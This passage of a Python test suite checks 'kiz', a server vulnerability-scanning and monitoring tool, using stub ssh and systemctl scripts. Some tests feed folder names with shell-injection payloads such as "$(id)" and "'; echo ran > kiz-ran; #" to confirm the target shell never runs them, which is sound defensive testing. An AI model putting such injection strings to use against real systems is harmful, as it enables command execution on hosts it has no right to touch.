        self.assertEqual(len(cards), 2, old["findings"])                 # the Dockerfile's (an app's) and the container's
        self.stored_path().parent.mkdir(parents=True)
        shutil.copy(self.OLD_RESULT, self.stored_path())
        # this kiz, its kiz.toml without the registry: refused, and the cards stay, saying when they were read
        r = self.scan(self.BOTH_PLACES_DOCKERFILE, self.BOTH_PLACES_CONTAINERS, collected="2026-11-24T09:00:00+09:00")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.trivy_image_refs(), [])
        after = {f["id"]: f for f in self.stored()["findings"]}
        for fid in cards:
            self.assertIn(fid, after)
            self.assertEqual(after[fid]["checked"], self.BEFORE)
        [line] = self.not_checked()
        self.assertIn("/srv/myapp/Dockerfile", line)
        self.assertIn("コンテナ base", line)
        keys, _ = self.shown()
        self.assertIn("vuln|image|registry.example.invalid:5000/demo/base", keys)
        # allowed again: one pull for both places, read today, and no longer said not checked
        r = self.scan(self.BOTH_PLACES_DOCKERFILE, self.BOTH_PLACES_CONTAINERS, registries=["registry.example.invalid:5000"],
                      collected="2026-11-25T09:00:00+09:00")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.trivy_image_refs(), ["registry.example.invalid:5000/demo/base:1"])
        now = [f for f in self.stored()["findings"] if f.get("image") == "registry.example.invalid:5000/demo/base:1"]
        self.assertEqual(sorted(f["id"] for f in now), sorted(cards))
        self.assertFalse([f for f in now if f.get("checked") not in (None, "2026-11-25T09:00:00+09:00")])
        self.assertEqual(self.not_checked(), [])
        self.assertEqual(self.warnings(r), [])

    def test_an_image_trivy_cannot_pull_says_so_and_keeps_its_card_until_it_is_read_clean(self):
        api = [{"name": "api", "image": "ghcr.io/org/api:1"}]
        r = self.scan("FROM nginx:1.27-alpine\n", api, collected="2026-11-23T09:00:00+09:00")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.not_checked(), [])
        card = next(f["id"] for f in self.stored()["findings"] if f.get("image") == "ghcr.io/org/api:1")
        # Trivy cannot pull it now: its card stays, and the 台帳 says why it was not checked
        (self.root / "trivy.fail").write_text("ghcr.io/org/api:1\n")
        r = self.scan("FROM nginx:1.27-alpine\n", api, collected="2026-11-24T09:00:00+09:00")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(card, {f["id"] for f in self.stored()["findings"]})
        [line] = self.not_checked()
        self.assertTrue(line.startswith("ghcr.io/org/api:1（コンテナ api）"), line)
        self.assertIn("取れませんでした", line)
        # read again with nothing to fix: the card and the note go
        (self.root / "trivy.fail").unlink()
        (self.root / "trivy.clean").write_text("ghcr.io/org/api:1\n")
        r = self.scan("FROM nginx:1.27-alpine\n", api, collected="2026-11-25T09:00:00+09:00")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn(card, {f["id"] for f in self.stored()["findings"]})
        self.assertEqual(self.not_checked(), [])

    def test_kiz_server_s_own_pinned_parts_are_still_checked(self):
        # ./kiz scan kiz-server sends its bundle as "kiz server": kiz's parts run tag@digest (versions.env)
        pinned = "postgres:18.6@sha256:" + "e" * 64
        r = self.scan("FROM python:3.14.10-slim-trixie\n", [{"name": "kiz-zabbix-db-1", "image": pinned}],
                      source="kiz server")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(sorted(self.trivy_image_refs()), [pinned, "python:3.14.10-slim-trixie"])
        keys, _ = self.shown("kiz server")
        self.assertIn("vuln|kiz-image", keys)
        self.assertEqual(self.not_checked("kiz server"), [])

    def test_a_kiz_toml_from_before_this_kiz_and_none_at_all_take_the_public_registries(self):
        # an installed kiz's kiz.toml has no [images]; ./kiz scan-ingest must not make config/kiz.toml a folder
        for case in ("no [images]", "no kiz.toml"):
            with self.subTest(case):
                self.setUp()
                self._installed()
                path = self.root / "config" / "kiz.toml"
                if case == "no kiz.toml":
                    path.unlink()
                else:
                    path.write_text((REPO / "config" / "kiz.example.toml").read_text().split("[images]")[0])
                r = self.scan(self.DOCKERFILE, self.CONTAINERS, keep_toml=True)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(sorted(self.trivy_image_refs()), ["ghcr.io/org/app:2", "nginx:1.27-alpine"])
                self.assertEqual(len(self.warnings(r)), len(self.REFUSED), r.stderr)
                if case == "no kiz.toml":
                    self.assertFalse(path.exists())
                    [listing] = [a for a in self.argv() if "docker-images" in a]
                    self.assertFalse([a for a in listing if "kiz.toml" in a], listing)

    def test_a_kiz_toml_with_a_bad_registry_scans_no_image_and_keeps_the_results(self):
        r = self.scan(self.DOCKERFILE, self.CONTAINERS, collected="2026-11-24T09:00:00+09:00")
        self.assertEqual(r.returncode, 0, r.stderr)
        kept = self.stored_path().read_bytes()
        for bad in (["https://registry.example.invalid/"], ["registry.example.invalid:65536"], "registry.example.invalid"):
            with self.subTest(bad=bad):
                r = self.scan(self.DOCKERFILE, self.CONTAINERS, registries=bad)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("images.registries" if isinstance(bad, list) else "images", r.stderr)
                self.assertIn("No image was scanned", r.stderr)
                self.assertIn("its last results are kept", r.stderr)
                self.assertEqual(self.trivy_image_refs(), [])
                self.assertFalse([a for a in self.argv() if "ingest-host" in a])
                self.assertEqual(self.stored_path().read_bytes(), kept)
                self.assertEqual(list(self.root.glob(".scan.*")), [])


class UiCommandTest(unittest.TestCase):
    """scripts/lib/ui.sh: a command to copy is cyan, and the part the user types is yellow and explained below.

    Without it, "<the address batch01 uses to reach kiz server>" sat inside a cyan line nobody could read
    as "replace this" (2026-11-14).
    """

    def run_ui(self, snippet, **env):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            copy_ui_lib(root)
            return subprocess.run(["bash", "-c", f'source scripts/lib/ui.sh; {snippet}'], cwd=root, capture_output=True,
                                  text=True, env={**os.environ, **env}, timeout=30)

    def test_the_part_to_type_stands_out_and_is_explained(self):
        r = self.run_ui('cmd_err "./kiz scan app01 <folder>"; fill_err "<folder>" "the folder that holds your programs"',
                        CLICOLOR_FORCE="1")
        line, why = r.stderr.splitlines()
        self.assertIn(f"{CYAN}./kiz scan app01 ", line)
        self.assertIn(f"{YELLOW}<folder>", line)
        self.assertIn(f"{YELLOW}<folder>", why)
        self.assertIn("the folder that holds your programs", why)

    def test_an_error_says_what_happened_then_the_command_on_its_own_line(self):
        r = self.run_ui('die_cmd "kiz is not installed here yet." "./kiz install"', CLICOLOR_FORCE="1")
        self.assertEqual(r.returncode, 1)
        first, second = r.stderr.splitlines()
        self.assertIn("ERROR:", first)
        self.assertNotIn("./kiz", first)
        self.assertEqual(second, f"      {CYAN}./kiz install\033[0m")

    def test_no_server_set_says_what_to_type(self):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            (root / "scripts").mkdir()
            shutil.copy(REPO / "scripts" / "server.sh", root / "scripts" / "server.sh")
            copy_ui_lib(root)
            env = {k: v for k, v in os.environ.items() if k not in ("KIZ_SERVER", "KIZ_SERVER_DIR")}
            r = subprocess.run([str(root / "scripts" / "server.sh"), "status"], capture_output=True, text=True,
                               env=env, cwd=root, timeout=30)
        self.assertIn("echo <ssh name> > .kiz-server", r.stderr)
        self.assertIn("<ssh name>: the name you use with ssh to log in to kiz server", r.stderr)

    def test_without_colors_the_text_is_unchanged(self):
        r = self.run_ui('cmd_err "./kiz scan app01"; cmd_out "ssh -N app01"', NO_COLOR="1")
        self.assertEqual(r.stderr, "      ./kiz scan app01\n")
        self.assertEqual(r.stdout, "      ssh -N app01\n")


def main_lines(script: Path) -> str:
    """A setup script's main part (after the functions), without its comments: a step commented out is no step."""
    text = script.read_text()
    main = text[text.index("(return 0 2>/dev/null)"):]
    return "\n".join(l for l in main.splitlines() if not l.lstrip().startswith("#"))


class ScanHostSaysWhatItCannotCheckTest(unittest.TestCase):
    """./kiz scan <ssh-host>: a folder kiz cannot read libraries from, and a scan with no folder, are said at once.

    Nothing else tells: the dashboard shows no problem for an app whose libraries were never read, and the
    list of files kiz reads was only in the README.
    """

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        for name in ("scan-host.sh", "wazuh-agent-setup.sh", "zabbix-agent-setup.sh", "otel-agent-setup.sh",
                     "falco-agent-setup.sh", "crowdsec-agent-setup.sh", "crowdsec-items.txt", "kiz-agent"):
            shutil.copy(REPO / "scripts" / name, self.root / "scripts" / name)
        (self.root / "config").mkdir()
        shutil.copy(REPO / "config" / "betterleaks.toml", self.root / "config" / "betterleaks.toml")
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\nZABBIX_VERSION=8.0.0\n" + self.BETTERLEAKS +
                                                ScanHostSaysWhatItCannotCheckTest.OTEL_PINS +
                                                ScanHostSaysWhatItCannotCheckTest.FALCO_PINS +
                                                ScanHostSaysWhatItCannotCheckTest.CROWDSEC_PINS)
        copy_ui_lib(self.root)
        # kiz server stand-in: the Wazuh manager's agent list ($AGENTS), or the bundle sent for scanning
        (self.root / "scripts" / "on-server.sh").write_text(
            '#!/usr/bin/env bash\nprintf "%s\\n" "${KIZ_SERVER:-}" >> "$(dirname "$0")/../server.names"\n'
            'if [[ "$*" == *agent_control* ]]; then [[ -n "${AGENTS_FAIL:-}" ]] && exit 1; printf "%b" "${AGENTS:-}"; exit 0; fi\n'
            # the agents older than kiz server's Wazuh ($OUTDATED)
            'if [[ "$*" == *agent_upgrade* ]]; then printf "%b" "${OUTDATED:-All agents are updated.\\n}"; exit 0; fi\n'
            # whether kiz made the key its Wazuh agent connects with ($KEYED; KEYED_FAIL=1: no answer)
            'if [[ "$*" == *"agent-key keyed wazuh"* ]]; then [[ -n "${KEYED_FAIL:-}" ]] && exit 1; echo "${KEYED-kiz}"; exit 0; fi\n'
            # whether its kiz agent reports ($REPORTED: kiz-agent-reported's exit, 3 with the hours on stdout)
            # REPORTED=down: kiz-core not running (docker exec exits 1, nothing printed)
            'if [[ "$*" == *kiz-agent-reported* ]]; then cat > /dev/null; r="${REPORTED:-ok}"; [[ "$r" == down ]] && exit 1; echo "kiz-reported=$r"; exit 0; fi\n'
            # the files config/kiz.toml skips ($SKIP, one a line; SKIP_FAIL=1: no answer)
            'if [[ "$*" == "./kiz core secrets-skip" ]]; then [[ -n "${SKIP_FAIL:-}" ]] && exit 1; printf "%b" "${SKIP:-}"; '
            '[[ -n "${SKIP_CUT:-}" ]] || echo "secrets-skip: complete"; exit 0; fi\n'
            # the hosts on kiz server's Zabbix ($ZABBIX; ZABBIX_FAIL=1: no answer)
            'if [[ "$*" == *zabbix-hosts* ]]; then [[ -n "${ZABBIX_FAIL:-}" ]] && exit 1; '
            'printf "%b" "${ZABBIX-zabbix\\tbatch01\\tavailable\\nzabbix-hosts: complete\\n}"; exit 0; fi\n'
            # the targets whose Collector sends to kiz server's gateway ($OTEL; OTEL_FAIL=1: no answer)
            'if [[ "$*" == *otel-hosts* ]]; then [[ -n "${OTEL_FAIL:-}" ]] && exit 1; '
            'printf "%b" "${OTEL-otel\\tbatch01\\tok\\notel-hosts: complete\\n}"; exit 0; fi\n'
            'cat > "$(dirname "$0")/../bundle.tar"\n')
        (self.root / "scripts" / "on-server.sh").chmod(0o755)
        # the Wazuh agent's and the kiz agent's setup over ssh (tested for real in tests/test_scan_install.py): its
        # arguments, logged; it ends as $INSTALL_RC says
        (self.root / "scripts" / "scan-install.sh").write_text(
            '#!/usr/bin/env bash\nprintf "%s\\n" "$*" >> "$(dirname "$0")/../install.log"\n'
            'printf "%s\\n" "${KIZ_SERVER:-}" >> "$(dirname "$0")/../server.names"\nexit "${INSTALL_RC:-0}"\n')
        (self.root / "scripts" / "scan-install.sh").chmod(0o755)
        (self.root / "bin").mkdir()
        # ssh stand-in: logs the call and runs the command here (drops the -o options and the host name);
        # ssh -G <kiz server> names it 10.0.0.5
        (self.root / "bin" / "ssh").write_text('#!/usr/bin/env bash\nprintf "%s\\n" "$*" >> "$(dirname "$0")/../ssh.log"\n'
                                               # $SSH_G_MORE: more of the user's ~/.ssh/config, as ssh -G prints it
                                               '[[ "$1" == -G ]] && { echo "hostname 10.0.0.5"; [[ -n "${SLOW_SSH_G:-}" ]] && sleep 0.3; echo "user ${SSH_USER:-webuser}"; printf "%b" "${SSH_G_MORE:-}"; exit 0; }\n'
                                               # kiz's own connection: opened (-N) and closed (-O) at once; SSH_OPEN_FAIL: the host key is not known
                                               '[[ -n "${SSH_OPEN_FAIL:-}" && " $* " == *" -N "* ]] && { echo "$SSH_OPEN_FAIL" >&2; exit 255; }\n'
                                               'for a in "$@"; do [[ "$a" == -N || "$a" == -O ]] && exit 0; done\n'
                                               'while [[ "$1" == -* ]]; do if [[ "$1" == -o ]]; then shift 2; elif [[ "$1" == -- ]]; then shift; break; else shift; fi; done\nshift\n'
                                               # a broken-into target: the tar it sends for an app ($SENT_TAR), or for
                                               # the rpm database ($SENT_RPM_TAR, which also makes it an rpm server)
                                               '[[ -n "${SENT_TAR:-}" && "$*" == *"tar --"*"-cf - -T -"* ]] && { echo "sent the tar made here" >> "$(dirname "$0")/../ssh.log"; f="$(dirname "$0")/../sent-once"; '
                                               '[[ -n "${SENT_TAR2:-}" && -e "$f" ]] && exec cat "$SENT_TAR2"; : > "$f"; exec cat "$SENT_TAR"; }\n'
                                               '[[ -n "${SENT_RPM_TAR:-}" && "$*" == "test -r /var/lib/dpkg/status" ]] && exit 1\n'
                                               '[[ -n "${SENT_RPM_TAR:-}" && "$*" == "test -r /var/lib/rpm/Packages"* ]] && exit 0\n'
                                               '[[ -n "${SENT_RPM_TAR:-}" && "$*" == *"tar --hard-dereference -cf - "* ]] && { echo "sent the tar made here" >> "$(dirname "$0")/../ssh.log"; exec cat "$SENT_RPM_TAR"; }\n'
                                               # the target's /etc: $TARGET_ETC when a test makes one (else this machine's)
                                               'c="$*"; [[ -z "${TARGET_ETC:-}" ]] || c="${c//\\/etc\\//$TARGET_ETC/}"\n'
                                               # ... and its /usr/lib and /var/lib ($TARGET_USR_LIB, $TARGET_VAR_LIB)
                                               '[[ -z "${TARGET_USR_LIB:-}" ]] || c="${c//\\/usr\\/lib\\//$TARGET_USR_LIB/}"\n'
                                               '[[ -z "${TARGET_VAR_LIB:-}" ]] || c="${c//\\/var\\/lib\\//$TARGET_VAR_LIB/}"\n'
                                               # the connection drops on this command ($SSH_DROP_ON): ssh exits 255
                                               '[[ -n "${SSH_DROP_ON:-}" && "$*" == "$SSH_DROP_ON" ]] && exit 255\n'
                                               # whether the target has sudo ($TARGET_SUDO: what kiz's question there prints; it has)
                                               '[[ "$*" == *"command -v sudo"* ]] && { echo "${TARGET_SUDO:-yes}"; exit 0; }\n'
                                               # what the CrowdSec line put on the target ($CROWDSEC_STAMP)
                                               '[[ "$*" == *kiz-crowdsec/kiz-stamp* ]] && { printf "%s" "${CROWDSEC_STAMP-}"; exit 0; }\n'
                                               # the look-up the Collector's line wrote on the target ($OTEL_LOOK_UP)
                                               '[[ "$*" == *bin/kiz-otel-hosts* ]] && { printf "%s" "${OTEL_LOOK_UP-}"; exit 0; }\n'
                                               # the unit the Falco line wrote on the target ($FALCO_UNIT)
                                               '[[ "$*" == *system/kiz-falco.service* ]] && { printf "%s" "${FALCO_UNIT-}"; exit 0; }\n'
                                               # kiz's rules there: this kiz's unless $FALCO_RULES says otherwise
                                               '[[ "$*" == *kiz-falco/rules.d/90-kiz_exceptions.yaml* ]] && { printf "%s" "${FALCO_RULES-ancestor7=%proc.aexepath[7]}"; exit "${FALCO_RULES_RC:-0}"; }\n'
                                               # the SSH user's login shell there ($TARGET_SHELL; bash)
                                               '[[ -z "${TARGET_SHELL:-}" ]] || exec "$TARGET_SHELL" -c "$c"\n'
                                               'exec bash -o pipefail -c "$c"\n')
        # whether the target reaches kiz server's agent ports (timeout 8 bash -c </dev/tcp/...): REACH=1 no
        (self.root / "bin" / "timeout").write_text('#!/usr/bin/env bash\nexit "${REACH:-0}"\n')
        (self.root / "bin" / "timeout").chmod(0o755)
        # no Wazuh manager on this machine unless a test says so (the real docker would find this PC's)
        (self.root / "bin" / "docker").write_text("#!/usr/bin/env bash\nexit 0\n")
        (self.root / "bin" / "docker").chmod(0o755)
        (self.root / "bin" / "ssh").chmod(0o755)
        (self.root / "bin" / "dpkg-query").write_text("#!/usr/bin/env bash\nexit 1\n")
        (self.root / "bin" / "dpkg-query").chmod(0o755)
        # the target's host name ($TARGET_NAME), as hostname -f prints it there
        # (hostname without -f: this machine's own name, for "On this machine (...)")
        (self.root / "bin" / "hostname").write_text('#!/usr/bin/env bash\n[[ "${1:-}" == -f ]] && { printf "%s\\n" '
                                                    '"${TARGET_NAME-batch01.example}"; exit 0; }\n'
                                                    '[[ -z "${1:-}" && -n "${TARGET_SHORT+x}" ]] && { printf "%s\\n" "$TARGET_SHORT"; exit 0; }\n'
                                                    f'exec {shutil.which("hostname")} "$@"\n')
        (self.root / "bin" / "hostname").chmod(0o755)
        # the target's CPU type ($TARGET_ARCH), as uname -m prints it there (else this machine's)
        (self.root / "bin" / "uname").write_text('#!/usr/bin/env bash\n[[ "$*" == -m && -n "${TARGET_ARCH:-}" ]] && '
                                                 '{ echo "$TARGET_ARCH"; exit 0; }\n'
                                                 f'exec {shutil.which("uname")} "$@"\n')
        (self.root / "bin" / "uname").chmod(0o755)
        self.srv = Path(self.tmp.name) / "srv"
        (self.srv / "scripts").mkdir(parents=True)
        (self.srv / "scripts" / "job.py").write_text("print(1)\n")
        (self.srv / "web").mkdir()
        (self.srv / "web" / "package-lock.json").write_text("{}")

    # what a folder's name may hold: each must reach the target's shell as one word, whichever shell that is
    ODD_NAMES = ("a\tb", "it's", "a\t'b' c", "back\\slash", "$HOME `id` $(id)", "\t'; echo ran > kiz-ran; #", "業務", "*[a]?")

    def sent_apps(self):
        """The apps of the bundle kiz server gets: {folder: what its package-lock.json holds}."""
        with tarfile.open(self.root / "bundle.tar") as tar:
            apps = json.load(tar.extractfile("./meta.json"))["apps"]
            return {folder: tar.extractfile(f"./apps/{name}/package-lock.json").read().decode() for name, folder in apps.items()}

    def test_a_folders_name_is_only_a_name_to_the_targets_shell(self):
        # Ubuntu and Debian give an account made with useradd /bin/sh (dash), which does not read bash's $'...'
        root = Path(self.tmp.name) / "odd"
        names = (*self.ODD_NAMES, "new\nline")   # found on the target, not typed: a line break too
        for i, name in enumerate(names):
            (root / name).mkdir(parents=True)
            (root / name / "package-lock.json").write_text(f'{{"n": {i}}}')
            (root / name / ".git").mkdir()
            (root / name / ".git" / "HEAD").write_text(f"ref: refs/heads/branch{i}\n")
        want = {f"{root}/{name}": f'{{"n": {i}}}' for i, name in enumerate(names)}
        for shell in ("dash", "bash"):
            with self.subTest(shell=shell):
                r = self.scan(str(root), TARGET_SHELL=shell)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(self.sent_apps(), want)
                with tarfile.open(self.root / "bundle.tar") as tar:   # each one's own repository was read too
                    apps = json.load(tar.extractfile("./meta.json"))["apps"]
                    self.assertEqual({folder: tar.extractfile(f"./apps/{app}/.kiz-branch").read().decode() for app, folder in apps.items()},
                                     {f"{root}/{name}": f"branch{i}" for i, name in enumerate(names)})
                self.assertEqual(list(Path(self.tmp.name).rglob("kiz-ran")), [])

    def test_a_folder_given_or_skipped_by_name_is_only_a_name_to_the_targets_shell(self):
        for name in self.ODD_NAMES:
            root = Path(self.tmp.name) / "given" / name
            for app in ("web", f"skip{name}"):
                (root / app).mkdir(parents=True)
                (root / app / "package-lock.json").write_text("{}")
            for sub in ("keep", f"in{name}"):
                (root / "web" / sub).mkdir()
                (root / "web" / sub / "Dockerfile").write_text("FROM scratch\n")
            with self.subTest(name=name):
                r = self.scan(str(root), "--skip", str(root / f"skip{name}"), "--skip", str(root / "web" / f"in{name}"), TARGET_SHELL="dash")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(self.sent_apps(), {f"{root}/web": "{}"})
                with tarfile.open(self.root / "bundle.tar") as tar:   # the folder skipped inside the app, and only that one
                    self.assertEqual([m.name for m in tar.getmembers() if m.name.endswith("/Dockerfile")], ["./apps/web/keep/Dockerfile"])
                self.assertEqual(list(Path(self.tmp.name).rglob("kiz-ran")), [])

    def test_the_command_to_copy_for_an_app_without_a_lock_file_is_safe_in_the_targets_shell(self):
        # shown to run on the target: a name a terminal or another shell would act on is not put in it
        inside = "Run it inside that app's folder (cd there first)"
        for name, cmd, said in (("it's", r"pip freeze > '{}it'\''s'/requirements.txt", False), ("a\t'; id; '", "pip freeze > requirements.txt", True)):
            folder = Path(self.tmp.name) / "nolock" / name
            folder.mkdir(parents=True)
            with self.subTest(name=name):
                r = self.scan(str(folder), TARGET_SHELL="dash")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn(cmd.replace("{}", f"{folder.parent}/") + "\n", r.stderr)
                self.assertEqual(inside in r.stderr, said)

    CONNECTED = "   ID: 003, Name: batch01, IP: any, Active\n"
    # the signing keys the lines carry (versions.env's), and Betterleaks' pins (samples)
    REPO_KEYS = "WAZUH_REPO_KEY_FPR=0DCFCA5547B19D2A6099506096B3EE5F29111145\nZABBIX_REPO_KEY_FPR=4C3D6F2CC75F5146754FC374D913219AB5333005\n"
    BETTERLEAKS = (REPO_KEYS + "BETTERLEAKS_VERSION=1.9.0\nBETTERLEAKS_SHA256_LINUX_X64=" + "a" * 64 +
                   "\nBETTERLEAKS_SHA256_LINUX_ARM64=" + "b" * 64 + "\n")
    # the Collector's and step's downloads the OTel line checks (samples)
    OTEL_PINS = ("OTELCOL_VERSION=0.166.0\nOTELCOL_SHA256_LINUX_X64=" + "c" * 64 + "\nOTELCOL_SHA256_LINUX_ARM64=" + "d" * 64 +
                 "\nSTEP_VERSION=0.31.0\nSTEP_SHA256_LINUX_X64=" + "e" * 64 + "\nSTEP_SHA256_LINUX_ARM64=" + "f" * 64 + "\n")
    NO_OTEL = "otel-hosts: complete\\n"
    # Falco's downloads the Falco line checks (samples)
    FALCO_PINS = ("FALCO_VERSION=0.45.2\nFALCO_SHA256_LINUX_X64=" + "1" * 64 + "\nFALCO_SHA256_LINUX_ARM64=" + "2" * 64 +
                  "\nFALCO_INCUBATING_RULES_VERSION=6.0.1\nFALCO_INCUBATING_RULES_SHA256=" + "3" * 64 +
                  "\nFALCO_SANDBOX_RULES_VERSION=6.2.0\nFALCO_SANDBOX_RULES_SHA256=" + "4" * 64 + "\n")
    # CrowdSec's download and the commits its rules come from, which the CrowdSec line checks (samples)
    CROWDSEC_PINS = ("CROWDSEC_VERSION=1.8.2\nCROWDSEC_SHA256_LINUX_X64=" + "5" * 64 + "\nCROWDSEC_HUB_COMMIT=" + "6" * 40 +
                     "\nCROWDSEC_SECLISTS_COMMIT=" + "7" * 40 + "\n")

    def scan(self, *args, agent="active", agents=CONNECTED, falco="active", crowdsec="active", timeout=60, **env_more):
        # systemctl on the target: whether the Wazuh agent runs there ($agent), kiz's Falco ($falco) and CrowdSec
        (self.root / "bin" / "systemctl").write_text(
            f'#!/usr/bin/env bash\ns={agent}\n[[ "$*" == *kiz-falco* ]] && s={falco}\n'
            f'[[ "$*" == *kiz-crowdsec* ]] && s={crowdsec}\necho "$s"\n[[ "$s" == active ]]\n')
        (self.root / "bin" / "systemctl").chmod(0o755)
        target = env_more.pop("HOST", "batch01")   # the argument, not a variable for the script
        env_more.setdefault("CROWDSEC_STAMP", crowdsec_stamp())
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0",
               "AGENTS": "Wazuh agent_control. List of available agents:\n   ID: 000, Name: wazuh.manager (server), IP: 127.0.0.1, Active/Local\n" + agents,
               "KIZ_SERVER": "kizsrv", **env_more}
        env = {k: v for k, v in env.items() if v is not None}
        # the target's file names are bytes: a name that is not UTF-8 is no error here
        return subprocess.run([str(self.root / "scripts" / "scan-host.sh"), target, *args], capture_output=True,
                              text=True, errors="replace", env=env, cwd=self.tmp.name, timeout=timeout)

    def ssh_calls(self):
        log = self.root / "ssh.log"
        return log.read_text() if log.exists() else ""

    NO_SUDO_HEAD = "NOTE: batch01 has no sudo, so kiz cannot put its agents there. On batch01:\n"
    NO_SUDO_NOTE = (NO_SUDO_HEAD +
                    "  checked:     its OS packages (vulnerabilities, end of life) and whether it needs a restart, on every\n"
                    "               ./kiz scan batch01; the apps in a folder, when you give it: ./kiz scan batch01 <folder>\n"
                    "  not watched: whether it is up; its CPU, memory and disk; break-ins (changed system files, suspicious\n"
                    "               logins, weak OS settings); SSH password guessing and probes of its web servers;\n"
                    "               secret values (keys, passwords) left in its apps' files\n")

    def test_a_host_without_sudo_says_what_kiz_cannot_watch_there_and_the_scan_ends_well(self):
        # a shared host (2026-12-29): every scan said 5 WARNs, an ERROR and 4 lines that cannot run there
        r = self.scan(str(self.srv / "web"), agent="inactive", agents="", falco="inactive", crowdsec="inactive",
                      TARGET_SUDO="no", ZABBIX="zabbix-hosts: complete\\n", OTEL=self.NO_OTEL, TARGET_ARCH="x86_64")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(self.NO_SUDO_NOTE + "  To have it watched, use a server where your user can run sudo (a VPS), or ask "
                      "the hosting company for sudo.\n", r.stderr)
        self.assertNotIn("WARN: no ", r.stderr)
        self.assertNotIn("ERROR", r.stderr)
        self.assertNotIn("sudo env", r.stderr)
        self.assertNotIn("To add them", r.stderr)
        self.assertEqual(self.installs(), [])
        # the OS packages and the app were sent all the same; what runs there is not known (kiz did not ask kiz server)
        names = subprocess.run(["tar", "-tf", str(self.root / "bundle.tar")], capture_output=True, text=True).stdout
        self.assertIn("./apps/web/package-lock.json", names)
        self.assertIn("./rootfs/var/lib/dpkg/status", names)
        mon = subprocess.run(["tar", "-xOf", str(self.root / "bundle.tar"), "./monitoring.json"], capture_output=True,
                             text=True).stdout
        self.assertEqual(json.loads(mon), {"wazuh": "unknown", "zabbix": "unknown", "otel": "unknown"})

    def test_a_host_without_sudo_or_a_package_database_claims_no_os_check(self):
        empty = Path(self.tmp.name) / "var-lib"
        empty.mkdir()
        r = self.scan(agent="inactive", agents="", falco="inactive", crowdsec="inactive", TARGET_SUDO="no",
                      TARGET_VAR_LIB=str(empty), ZABBIX="zabbix-hosts: complete\\n", OTEL=self.NO_OTEL)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("WARN: no dpkg/rpm database on batch01; OS packages are skipped", r.stderr)
        self.assertIn(self.NO_SUDO_HEAD + "  checked:     the apps in a folder (vulnerabilities, end of life), when you give it:\n"
                      "               ./kiz scan batch01 <folder>\n", r.stderr)

    def test_a_host_without_sudo_scanned_without_a_folder_still_has_its_os_checked(self):
        # the OS packages and reboot-required are read on every scan, a folder or none: the note says so
        r = self.scan(agent="inactive", agents="", falco="inactive", crowdsec="inactive", TARGET_SUDO="no",
                      ZABBIX="zabbix-hosts: complete\n", OTEL=self.NO_OTEL, TARGET_ARCH="x86_64")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(self.NO_SUDO_NOTE, r.stderr)
        names = subprocess.run(["tar", "-tf", str(self.root / "bundle.tar")], capture_output=True, text=True).stdout
        self.assertIn("./rootfs/var/lib/dpkg/status", names)

    def test_a_root_login_without_sudo_is_told_to_install_sudo(self):
        r = self.scan(agent="inactive", agents="", falco="inactive", crowdsec="inactive", TARGET_SUDO="no",
                      SSH_USER="root", ZABBIX="zabbix-hosts: complete\\n", OTEL=self.NO_OTEL)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(self.NO_SUDO_NOTE + "  To have it watched, install sudo there (on batch01, as root: apt-get install -y "
                      "sudo, or dnf install -y sudo), then scan it again.\n", r.stderr)
        self.assertEqual(self.installs(), [])

    def test_a_question_about_sudo_that_gets_no_answer_goes_on_as_before(self):
        # ssh dropped: whether sudo is there is not known, so the setup tries and says what it found
        r = self.scan(agent="inactive", agents="", TARGET_SUDO="no",
                      SSH_DROP_ON='if command -v sudo >/dev/null 2>&1; then echo yes; else echo no; fi')
        self.assertIn("command -v sudo", self.ssh_calls())
        self.assertNotIn("has no sudo", r.stderr)
        self.assertEqual(len(self.installs()), 1)

    def test_a_host_whose_key_ssh_never_records_gets_the_config_block_that_records_it(self):
        # ~/.ssh/config's Host * with UserKnownHostsFile /dev/null: "log in once" recorded nothing
        r = self.scan(str(self.srv / "web"), "--skip", str(self.srv / "web" / "x"), SSH_OPEN_FAIL="Host key verification failed.",
                      SSH_G_MORE="stricthostkeychecking false\\nuserknownhostsfile /dev/null\\n")
        self.assertEqual(r.returncode, 1)
        self.assertIn("ERROR: could not log in to batch01 over ssh: your ~/.ssh/config gives it UserKnownHostsFile "
                      "/dev/null, so ssh never records its host key, and kiz logs in only to a server whose host key "
                      "is recorded. Nothing was read or changed there. In ~/.ssh/config on this PC, put this block "
                      "before any Host * block that sets UserKnownHostsFile or StrictHostKeyChecking (ssh takes the "
                      "first value it reads):\n"
                      "      Host batch01\n"
                      "        StrictHostKeyChecking accept-new\n"
                      "        UserKnownHostsFile ~/.ssh/known_hosts\n", r.stderr)
        # the user chose accept-new (2026-12-29): a key is taken at first contact, a changed one stops ssh; no yes/no
        self.assertIn("    Then, on this PC, log in once from a network you trust, which records its host key (from then "
                      "on, ssh stops if the key changes). Then scan again:\n      ssh batch01 true\n", r.stderr)
        self.assertNotIn("answer yes", r.stderr)
        # the same scan again: a scan of folders sets nothing up, and its retry must not either
        self.assertIn(f"./kiz scan batch01 {self.srv / 'web'} --skip {self.srv / 'web' / 'x'}\n", r.stderr)
        self.assertNotIn("log in once yourself", r.stderr)

    def test_the_config_block_names_the_host_ssh_matches_for_a_user_at_host(self):
        r = self.scan(HOST="alice@batch01", SSH_OPEN_FAIL="Host key verification failed.",
